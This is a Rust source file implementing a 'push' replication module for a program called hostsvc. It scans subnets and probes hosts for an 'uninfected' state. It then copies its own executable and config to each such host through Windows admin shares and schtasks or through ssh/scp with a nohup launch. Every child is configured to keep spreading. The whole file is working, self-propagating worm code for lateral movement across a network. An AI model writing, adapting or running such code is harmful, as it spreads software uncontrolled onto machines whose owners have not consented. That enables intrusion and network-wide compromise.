//! push — push-mode replication: the avalanche on one button.
//!
//! A node with `[push] enabled = true` scans its subnets, TCP-probes every
//! host on its own listen port and installs itself on the uninfected ones:
//! copy exe + config, then remote-launch (schtasks on Windows, ssh on Unix).
//! Every installed child keeps `push.enabled = true`, so it becomes a
//! replication centre itself — the avalanche rolls on its own.
//!
//! Everything is best-effort, like [`crate::ble`] and [`crate::usb`]: failed
//! hosts go on a retry cooldown, the other channels (TCP, UDP, seeds) keep
//! working regardless.

use std::{
    collections::HashMap,
    net::{IpAddr, Ipv4Addr, SocketAddr, TcpStream, UdpSocket},
    path::{Path, PathBuf},
    process::Command,
    sync::atomic::{AtomicUsize, Ordering},
    thread,
    time::{Duration, Instant},
};

use wire::Config;

/// Temporary probe threads per fan-out batch. A /24 has 254 hosts; probing
/// them one-by-one with a 250 ms timeout would take minutes, so hosts are
/// probed in parallel batches. The threads die with the cycle.
const PROBE_FANOUT: usize = 16;

/// Start the push replication thread. The caller gates on `push.enabled`.
pub fn run_push(config: Config, exe_path: PathBuf) {
    thread::spawn(move || {
        // Our own address, used as the seeds anchor for every child. Best
        // effort: if the primary IPv4 cannot be derived, children start
        // without a seed override and rely on the other channels.
        let self_ip = primary_ipv4();
        match self_ip {
            Some(ip) => eprintln!("[hostsvc] push: primary address {ip}, scanning…"),
            None => eprintln!("[hostsvc] push: no primary IPv4 — children get no seed anchor"),
        }
        let mut cooldowns: HashMap<IpAddr, Instant> = HashMap::new();
        let interval = Duration::from_secs(config.push.scan_interval_secs.max(1));
        loop {
            match push_cycle(&config, &exe_path, self_ip, &mut cooldowns) {
                Ok(0) => {}
                Ok(n) => eprintln!("[hostsvc] push: {n} child node(s) installed this cycle"),
                Err(e) => eprintln!("[hostsvc] push: cycle failed: {e}"),
            }
            thread::sleep(interval);
        }
    });
}

// ---- One scan cycle

/// One cycle: collect candidates, probe them in parallel batches, install up
/// to `max_per_cycle` children. Returns the number of successful installs.
fn push_cycle(
    cfg: &Config,
    exe: &Path,
    self_ip: Option<Ipv4Addr>,
    cooldowns: &mut HashMap<IpAddr, Instant>,
) -> Result<usize, String> {
    let candidates = collect_candidates(cfg, cooldowns);
    if candidates.is_empty() {
        return Ok(0);
    }

    // Parallel probes: each temporary thread walks one batch of ≤16 hosts
    // sequentially; batches run at the same time.
    let timeout = Duration::from_millis(cfg.push.probe_timeout_ms.max(1));
    let port = cfg.network.listen_port;
    let mut uninfected = Vec::new();
    thread::scope(|scope| {
        let mut handles = Vec::new();
        for batch in candidates.chunks(PROBE_FANOUT) {
            let owned: Vec<IpAddr> = batch.to_vec();
            handles.push(scope.spawn(move || {
                owned
                    .into_iter()
                    // probe == true  → port open  → hostsvc already runs there
                    // probe == false → refused/timeout → uninfected candidate
                    .filter(|ip| !probe(*ip, port, timeout))
                    .collect::<Vec<IpAddr>>()
            }));
        }
        for handle in handles {
            if let Ok(list) = handle.join() {
                uninfected.extend(list);
            }
        }
    });

    let mut installed = 0;
    for ip in uninfected.into_iter().take(cfg.push.max_per_cycle.max(1)) {
        let name = child_name(&ip);
        match install_child(cfg, exe, ip, self_ip) {
            Ok(()) => {
                cooldowns.remove(&ip);
                installed += 1;
                eprintln!("[hostsvc] push: installed {name} on {ip}");
            }
            Err(e) => {
                eprintln!("[hostsvc] push: {ip} failed: {e}");
                cooldowns.insert(ip, Instant::now());
            }
        }
    }
    Ok(installed)
}

/// Every host in the resolved subnets that is not on a failed-install
/// cooldown. Own addresses are filtered out by the probe itself (our port is
/// open there), so no special-casing is needed.
fn collect_candidates(cfg: &Config, cooldowns: &HashMap<IpAddr, Instant>) -> Vec<IpAddr> {
    let mut out = Vec::new();
    for (network, prefix) in resolve_subnets(&cfg.push.subnets) {
        for ip in subnet_hosts(network, prefix) {
            let cooling = cooldowns
                .get(&ip)
                .map(|t| t.elapsed().as_secs() < cfg.push.retry_cooldown_secs)
                .unwrap_or(false);
            if !cooling {
                out.push(ip);
            }
        }
    }
    out
}

/// Explicit `[push] subnets` win; an empty list derives a single /24 from the
/// primary interface address.
fn resolve_subnets(configured: &[String]) -> Vec<(u32, u32)> {
    let mut parsed = Vec::new();
    for spec in configured {
        match parse_subnet(spec) {
            Some(v) => parsed.push(v),
            None => eprintln!("[hostsvc] push: bad subnet spec {spec:?}"),
        }
    }
    if parsed.is_empty() {
        if let Some(ip) = primary_ipv4() {
            let network = u32::from(ip) & (!0u32 << 8); // /24
            parsed.push((network, 24));
        }
    }
    parsed
}

// ---- Network helpers

/// Best-effort primary IPv4: pick the route to 8.8.8.8 through a UDP socket
/// (nothing is sent) and read the local address the OS chose for it.
fn primary_ipv4() -> Option<Ipv4Addr> {
    let sock = UdpSocket::bind("0.0.0.0:0").ok()?;
    sock.connect("8.8.8.8:80").ok()?;
    match sock.local_addr().ok()? {
        SocketAddr::V4(v4) => Some(*v4.ip()),
        SocketAddr::V6(_) => None,
    }
}

/// Parse `"192.168.178.0/24"` into `(network_u32, prefix_len)`.
fn parse_subnet(spec: &str) -> Option<(u32, u32)> {
    let (addr, prefix) = spec.split_once('/')?;
    let octets: Vec<u32> = addr
        .split('.')
        .map(|o| o.trim().parse().ok())
        .collect::<Option<Vec<_>>>()?;
    if octets.len() != 4 || octets.iter().any(|o| *o > 255) {
        return None;
    }
    let prefix: u32 = prefix.trim().parse().ok()?;
    if prefix > 32 {
        return None;
    }
    let mut network = 0u32;
    for o in &octets {
        network = (network << 8) | o;
    }
    Some((network, prefix))
}

/// Every usable host address of a subnet (`network+1 .. broadcast-1`).
fn subnet_hosts(network: u32, prefix: u32) -> Vec<IpAddr> {
    let mask = if prefix == 0 { 0u32 } else { !0u32 << (32 - prefix) };
    let net = network & mask;
    let bcast = net | !mask;
    (net + 1..bcast).map(|v| IpAddr::V4(Ipv4Addr::from(v))).collect()
}

/// TCP-probe one host on our listen port. Open = a hostsvc instance already
/// runs there (including grandchildren we never saw in the peer table).
fn probe(host: IpAddr, port: u16, timeout: Duration) -> bool {
    TcpStream::connect_timeout(&SocketAddr::new(host, port), timeout).is_ok()
}

// ---- Child installation

/// Child node name: `node-<last octet of its IP>`.
fn child_name(ip: &IpAddr) -> String {
    match ip {
        IpAddr::V4(v4) => format!("node-{}", v4.octets()[3]),
        IpAddr::V6(v6) => format!("node-{}", v6.octets()[15]),
    }
}

/// The child's config: a clone of ours with its own name, a seed pointing at
/// us, and `push.enabled` kept on — every child is a replication centre too.
fn child_config(parent: &Config, self_ip: Option<Ipv4Addr>, ip: &IpAddr) -> Config {
    let mut child = parent.clone();
    child.node.name = child_name(ip);
    child.network.seeds = match self_ip {
        Some(v4) => vec![format!("{v4}:{}", parent.network.listen_port)],
        None => Vec::new(),
    };
    child
}

/// Where a child gets installed: explicit `push.remote_dir`, else
/// `C:\ProgramData\hostsvc` on Windows, `~/hostsvc` elsewhere.
fn remote_dir(parent: &Config) -> PathBuf {
    if !parent.push.remote_dir.is_empty() {
        return PathBuf::from(&parent.push.remote_dir);
    }
    #[cfg(windows)]
    {
        PathBuf::from(r"C:\ProgramData\hostsvc")
    }
    #[cfg(not(windows))]
    {
        home_dir().map(|h| h.join("hostsvc")).unwrap_or_else(|| PathBuf::from("./hostsvc"))
    }
}

#[cfg(not(windows))]
fn home_dir() -> Option<PathBuf> {
    std::env::var_os("HOME").map(PathBuf::from)
}

/// Write the child config to a temp file (then copied/scped to the child).
fn temp_config_file(child: &Config) -> Result<PathBuf, String> {
    let text = toml::to_string_pretty(child).map_err(|e| e.to_string())?;
    static COUNTER: AtomicUsize = AtomicUsize::new(0);
    let n = COUNTER.fetch_add(1, Ordering::Relaxed);
    let path = std::env::temp_dir().join(format!("hostsvc-push-{}-{n}.toml", std::process::id()));
    std::fs::write(&path, text).map_err(|e| e.to_string())?;
    Ok(path)
}

/// Copy + launch one child. Platform-specific transport, one result type.
fn install_child(cfg: &Config, exe: &Path, ip: IpAddr, self_ip: Option<Ipv4Addr>) -> Result<(), String> {
    let child = child_config(cfg, self_ip, &ip);
    let remote = remote_dir(cfg);
    let tmp = temp_config_file(&child)?;
    #[cfg(windows)]
    let result = install_child_windows(cfg, exe, &ip, &remote, &tmp);
    #[cfg(not(windows))]
    let result = install_child_unix(cfg, exe, &ip, &remote, &tmp);
    let _ = std::fs::remove_file(&tmp);
    result
}

#[cfg(windows)]
fn install_child_windows(cfg: &Config, exe: &Path, ip: &IpAddr, remote: &Path, tmp: &Path) -> Result<(), String> {
    let host = ip.to_string();
    let dir = unc_path(ip, remote);
    // mkdir first (copy refuses missing dirs); "already exists" is fine.
    let _ = Command::new("cmd").args(["/C", "mkdir", &dir]).output();
    let copy = |src: &Path, dst: &str| -> Result<(), String> {
        run(Command::new("cmd").args(["/C", "copy", "/Y", &src.to_string_lossy(), dst]))
    };
    copy(exe, &format!("{}\\hostsvc.exe", dir))?;
    copy(tmp, &format!("{}\\config.toml", dir))?;
    // Remote launch via Task Scheduler. /TR carries the *remote* local path.
    let tr = format!(
        "\"{}\" --config \"{}\"",
        remote.join("hostsvc.exe").display(),
        remote.join("config.toml").display()
    );
    let task_name = format!("hostsvc-{}", last_octet(ip));
    let mut create = Command::new("schtasks");
    create.args(["/Create", "/S", &host, "/TN", &task_name, "/TR", &tr, "/F"]);
    if !cfg.push.user.is_empty() {
        create.args(["/RU", &cfg.push.user]);
        if !cfg.push.password.is_empty() {
            create.args(["/RP", &cfg.push.password]);
        }
    }
    run(&mut create)?;
    run(Command::new("schtasks").args(["/Run", "/S", &host, "/TN", &task_name]))
}

#[cfg(not(windows))]
fn install_child_unix(cfg: &Config, exe: &Path, ip: &IpAddr, remote: &Path, tmp: &Path) -> Result<(), String> {
    let host = if cfg.push.user.is_empty() {
        ip.to_string()
    } else {
        format!("{}@{}", cfg.push.user, ip)
    };
    let dir = remote.to_string_lossy().to_string();
    let ssh_opts = ["-o", "BatchMode=yes", "-o", "StrictHostKeyChecking=accept-new"];
    let mut mkdir = Command::new("ssh");
    mkdir.args(ssh_opts);
    mkdir.args([host.clone(), format!("mkdir -p '{dir}'")]);
    run(&mut mkdir)?;
    let mut scp_exe = Command::new("scp");
    scp_exe.args(ssh_opts);
    scp_exe.args([exe.to_string_lossy().to_string(), format!("{host}:{dir}/hostsvc.exe")]);
    run(&mut scp_exe)?;
    let mut scp_cfg = Command::new("scp");
    scp_cfg.args(ssh_opts);
    scp_cfg.args([tmp.to_string_lossy().to_string(), format!("{host}:{dir}/config.toml")]);
    run(&mut scp_cfg)?;
    let mut launch = Command::new("ssh");
    launch.args(ssh_opts);
    launch.args([host, format!("nohup '{dir}/hostsvc' --config '{dir}/config.toml' >/dev/null 2>&1 &")]);
    run(&mut launch)
}

/// UNC form of a Windows path for admin-share access by IP:
/// `C:\ProgramData\hostsvc` → `\\192.168.1.5\C$\ProgramData\hostsvc`.
#[cfg(windows)]
fn unc_path(ip: &IpAddr, path: &Path) -> String {
    let text = path.to_string_lossy().replace('/', "\\");
    let bytes = text.as_bytes();
    if bytes.len() >= 2 && bytes[0].is_ascii_alphabetic() && bytes[1] == b':' {
        let rest = text[2..].trim_start_matches('\\');
        format!("\\\\{ip}\\{}$\\{}", bytes[0].to_ascii_uppercase(), rest)
    } else {
        format!("\\\\{ip}\\C$\\{}", text.trim_start_matches('\\'))
    }
}

fn last_octet(ip: &IpAddr) -> u8 {
    match ip {
        IpAddr::V4(v4) => v4.octets()[3],
        IpAddr::V6(v6) => v6.octets()[15],
    }
}

/// Run a command to completion; `Err` carries its stderr (or exit code).
fn run(cmd: &mut Command) -> Result<(), String> {
    let out = cmd.output().map_err(|e| e.to_string())?;
    if out.status.success() {
        return Ok(());
    }
    let err = String::from_utf8_lossy(&out.stderr);
    let err = err.trim();
    if err.is_empty() {
        Err(format!("exit {:?}", out.status.code()))
    } else {
        Err(err.to_string())
    }
}
